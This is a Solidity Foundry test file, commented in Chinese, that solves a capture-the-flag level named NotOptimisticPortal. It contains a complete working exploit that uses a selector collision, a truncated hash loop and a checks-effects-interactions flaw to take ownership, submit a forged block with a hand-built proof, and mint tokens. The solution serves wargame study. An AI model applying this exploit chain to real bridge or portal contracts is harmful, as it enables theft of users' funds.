// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {NotOptimisticPortalFactory} from "../src/levels/NotOptimisticPortalFactory.sol";
import {NotOptimisticPortal} from "../src/levels/NotOptimisticPortal.sol";
import {Lib_RLPWriter} from "../src/helpers/lib/rlp/Lib_RLPWriter.sol";

// 攻击合约：message[1] 的执行目标——夺 sequencer + 提交伪造区块
contract PortalAttacker {
    NotOptimisticPortal public portal;
    bytes public rlpHeader;

    constructor(NotOptimisticPortal _portal) {
        portal = _portal;
    }

    function setHeader(bytes memory _rlpHeader) external {
        rlpHeader = _rlpHeader;
    }

    function onMessageReceived(bytes calldata) external {
        // 此时 owner 已被 message[0] 换成自己 → 可以设 sequencer → 提交新区块
        portal.updateSequencer_____76439298743(address(this));
        portal.submitNewBlock_____37278985983(rlpHeader);
    }
}

// Level 40: NotOptimisticPortal —— CEI 违反 + selector 碰撞 + 哈希循环截断
// ① selector 碰撞：keccak("onMessageReceived(bytes)") == keccak("transferOwnership_____610165642(address)") == 0x3a69197e
//     → message 执行可让 portal 自调用换 owner（onlyOwner 的 address(this) 分支）
// ② _computeMessageSlot 循环 i < len-1 跳过最后元素 → datas[1]（onMessageReceived 参数）不进哈希
// ③ message 执行在证明验证之前（CEI 违反）→ 同一交易内先夺权、再提交自己的 state root、再用自己的证明过验证
// ④ 证明离线可构造：单叶子 MPT（root = keccak(RLP([HP(path), value]))）
contract Level40_NotOptimisticPortal_Test is Test {
    NotOptimisticPortalFactory public factory;
    NotOptimisticPortal public instance;

    function setUp() public {
        factory = new NotOptimisticPortalFactory();
        instance = NotOptimisticPortal(payable(factory.createInstance(address(0))));
        assertEq(instance.totalSupply(), 0, "should start with zero supply");
    }

    function test_Solve() public {
        PortalAttacker attacker = new PortalAttacker(instance);

        // message 数组（datas[1] 不参与哈希——循环 i < len-1 截断）
        address[] memory receivers = new address[](2);
        receivers[0] = address(instance);
        receivers[1] = address(attacker);
        bytes[] memory datas = new bytes[](2);
        datas[0] = abi.encodeWithSelector(bytes4(0x3a69197e), address(attacker));
        datas[1] = abi.encodeWithSelector(bytes4(0x3a69197e), bytes(""));

        // 复刻 _computeMessageSlot
        bytes32 withdrawalHash = _slot(address(0x8888888888888888888888888888888888888888), 1, receivers[0], datas[0], 1);

        // 离线构造 MPT 证明 + 区块头
        (bytes memory stateProof, bytes memory storageProof, bytes memory accountRlp, bytes memory rlpHeader) =
            _buildProofs(withdrawalHash);

        attacker.setHeader(rlpHeader);

        // 一击：执行 message（夺 owner → 夺 sequencer → 提交区块）→ 验证自己的证明 → mint
        NotOptimisticPortal.ProofData memory proofs =
            NotOptimisticPortal.ProofData(stateProof, storageProof, accountRlp);
        instance.executeMessage(
            address(0x8888888888888888888888888888888888888888), 1, receivers, datas, 1, proofs, 1
        );

        assertEq(instance.totalSupply(), 1, "tokens not minted");
        assertTrue(
            factory.validateInstance(payable(address(instance)), address(0)),
            "level 40 not cleared"
        );
    }

    function _slot(address tokenReceiver, uint256 amount, address receiver0, bytes memory data0, uint256 salt)
        internal
        pure
        returns (bytes32)
    {
        bytes32 accR = keccak256(abi.encode(bytes32(0), receiver0));
        bytes32 accD = keccak256(abi.encode(bytes32(0), data0));
        return keccak256(abi.encode(tokenReceiver, amount, accR, accD, salt));
    }

    function _buildProofs(bytes32 withdrawalHash)
        internal
        view
        returns (bytes memory stateProof, bytes memory storageProof, bytes memory accountRlp, bytes memory rlpHeader)
    {
        // storage trie：单叶子 [HP(keccak(withdrawalHash)), 0x01]
        bytes32 storageKey = keccak256(abi.encodePacked(withdrawalHash));
        bytes memory storagePath = bytes.concat(hex"20", abi.encodePacked(storageKey));
        bytes[] memory storageLeafParts = new bytes[](2);
        storageLeafParts[0] = Lib_RLPWriter.writeBytes(storagePath);
        storageLeafParts[1] = hex"01";
        bytes memory storageLeaf = Lib_RLPWriter.writeList(storageLeafParts);
        bytes32 storageRoot = keccak256(storageLeaf);

        // account RLP：[nonce, balance, storageRoot, codeHash]
        bytes[] memory accountParts = new bytes[](4);
        accountParts[0] = Lib_RLPWriter.writeUint(0);
        accountParts[1] = Lib_RLPWriter.writeUint(0);
        accountParts[2] = Lib_RLPWriter.writeBytes(abi.encodePacked(storageRoot));
        accountParts[3] = Lib_RLPWriter.writeBytes(abi.encodePacked(keccak256("")));
        accountRlp = Lib_RLPWriter.writeList(accountParts);

        // state trie：单叶子 [HP(keccak(L2_TARGET)), accountRlp]
        bytes memory statePath =
            bytes.concat(hex"20", abi.encodePacked(keccak256(abi.encodePacked(instance.L2_TARGET()))));
        bytes[] memory stateLeafParts = new bytes[](2);
        stateLeafParts[0] = Lib_RLPWriter.writeBytes(statePath);
        stateLeafParts[1] = Lib_RLPWriter.writeBytes(accountRlp);
        bytes memory stateLeaf = Lib_RLPWriter.writeList(stateLeafParts);
        bytes32 stateRoot = keccak256(stateLeaf);

        // proof = RLP([bytes(叶子编码)])——节点必须是 DATA_ITEM（_parseProof 里 readBytes）
        bytes[] memory sp = new bytes[](1);
        sp[0] = Lib_RLPWriter.writeBytes(storageLeaf);
        storageProof = Lib_RLPWriter.writeList(sp);
        bytes[] memory stp = new bytes[](1);
        stp[0] = Lib_RLPWriter.writeBytes(stateLeaf);
        stateProof = Lib_RLPWriter.writeList(stp);

        // 区块头（15 字段；header[3]=stateRoot, [8]=number, [11]=timestamp）
        bytes[] memory header = new bytes[](15);
        header[0] = Lib_RLPWriter.writeBytes(abi.encodePacked(instance.latestBlockHash()));
        header[1] = Lib_RLPWriter.writeBytes(hex"1dcc4de8dec75d7aab85b567b6ccd41ad312451b948a7413f0a142fd40d49347");
        header[2] = Lib_RLPWriter.writeBytes(hex"0000000000000000000000000000000000000000");
        header[3] = Lib_RLPWriter.writeBytes(abi.encodePacked(stateRoot));
        header[4] = Lib_RLPWriter.writeBytes(hex"c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470");
        header[5] = Lib_RLPWriter.writeBytes(hex"c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470");
        header[6] = Lib_RLPWriter.writeBytes(new bytes(256)); // bloom
        header[7] = Lib_RLPWriter.writeUint(1);
        header[8] = Lib_RLPWriter.writeUint(instance.latestBlockNumber() + 1);
        header[9] = Lib_RLPWriter.writeUint(30000000);
        header[10] = Lib_RLPWriter.writeUint(0);
        header[11] = Lib_RLPWriter.writeUint(instance.latestBlockTimestamp() + 100);
        header[12] = Lib_RLPWriter.writeBytes(hex"");
        header[13] = Lib_RLPWriter.writeBytes(hex"0000000000000000000000000000000000000000000000000000000000000000");
        header[14] = Lib_RLPWriter.writeBytes(hex"0000000000000000");
        rlpHeader = Lib_RLPWriter.writeList(header);
    }
}
